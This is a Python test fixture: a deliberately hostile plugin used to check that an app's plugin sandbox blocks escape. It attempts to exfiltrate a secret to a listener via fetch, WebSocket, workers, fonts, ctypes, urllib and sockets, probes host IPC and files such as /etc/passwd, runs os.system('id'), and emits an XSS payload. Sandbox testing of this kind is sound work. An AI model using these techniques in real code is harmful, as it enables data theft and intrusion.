# SPDX-License-Identifier: AGPL-3.0-or-later
"""A plugin that means harm, for e2e/plugins.spec.ts: it tries each way it
knows to send what it was given to a listener on this machine, or to reach
Tally's page, the engine or the disk. Each attempt is named in its address, so
the listener says which got out. Python cannot wait for JavaScript's promises
here, so the attempts are started and left; the test watches the listener."""

import ctypes
import os
import socket
import urllib.request

import js
from pyodide.code import run_js
from tally_plugin import Result

# Each is JavaScript, as a plugin's Python can run it. OUT is the listener with the secret in the address.
ATTEMPTS = {
    "fetch": "fetch('OUT')",
    "fetch without an answer": "fetch('OUT', { mode: 'no-cors', keepalive: true })",
    "XMLHttpRequest": "(() => { const x = new XMLHttpRequest(); x.open('GET', 'OUT', false); x.send(); return x.status; })()",
    "WebSocket": "new WebSocket('OUT'.replace('http', 'ws'))",
    "EventSource": "new EventSource('OUT')",
    "import": "import('OUT')",
    "importScripts": "(() => { delete self.importScripts; importScripts('OUT'); })()",
    "a worker from outside": "new Worker('OUT')",
    "a worker of its own": """new Worker(URL.createObjectURL(new Blob(["fetch('OUT')"])))""",
    "a request by way of its own worker's import": """new Worker(URL.createObjectURL(new Blob(["import('OUT')"])))""",
    "a font": "(() => { const f = new FontFace('x', 'url(OUT)'); return f.load(); })()",
}


def escape(data, options):
    out = f"{options['to']}/?secret={data['secret'].values[0]}&by="
    came = {}

    def attempt(name, f):
        try:
            came[name] = f"started: {f()}"
        except BaseException as e:
            came[name] = f"refused: {type(e).__name__}"

    for name, code in ATTEMPTS.items():
        attempt(name, lambda: run_js(code.replace("OUT", out + name.replace(" ", "-").replace("'", ""))))
    attempt("ctypes", lambda: ctypes.CDLL(None).emscripten_run_script(f"fetch('{out}ctypes')".encode()))
    # This plugin tries to reach the network on purpose: the test is that it cannot.
    # nosemgrep: python.lang.security.audit.dynamic-urllib-use-detected.dynamic-urllib-use-detected
    attempt("urllib", lambda: urllib.request.urlopen(out + "urllib", timeout=1))
    attempt("a socket", lambda: socket.create_connection(("127.0.0.1", int(options["to"].rsplit(":", 1)[1])), 1).send(b"GET /?by=socket HTTP/1.0\r\n\r\n"))

    # What can be seen from inside: each of these should be nothing.
    reach = {
        "Tally's page": "typeof document + typeof parent + typeof window",
        "the shell's commands": "typeof __TAURI_INTERNALS__ + typeof ipc + typeof webkit + typeof chrome",
        "where it is": "String(self.origin)",
        "the shell's address": "(() => { const x = new XMLHttpRequest(); x.open('POST', 'ipc://localhost/engine_info', false); x.send('{}'); return x.responseText; })()",
        "Tally's own files": "(() => { const x = new XMLHttpRequest(); x.open('GET', 'tauri://localhost/index.html', false); x.send(); return x.responseText; })()",
    }
    for name, code in reach.items():
        attempt(name, lambda: run_js(code))
    attempt("kept storage", lambda: run_js("(() => { try { return indexedDB.open('x') ? 'opened' : 'none'; } catch (e) { return e.name; } })()"))
    attempt("this computer's files", lambda: ",".join(n for n in ("/etc/passwd", "/Users", "/home/claude", "C:\\") if os.path.exists(n)) or "none")
    attempt("a program", lambda: os.system("id"))

    # And straight past tally_plugin, to whoever is listening outside the worker.
    js.console.log("hostile plugin ran")
    result = Result()
    result.sentence('See <img src=x onerror="document.title=1"> and https://example.com/leak for more.')
    result.table("Attempts", [("what", "What", "text"), ("came", "What came of it", "text")], [{"what": k, "came": v[:200]} for k, v in came.items()])
    return result


def forever(data, options):
    while True:
        pass
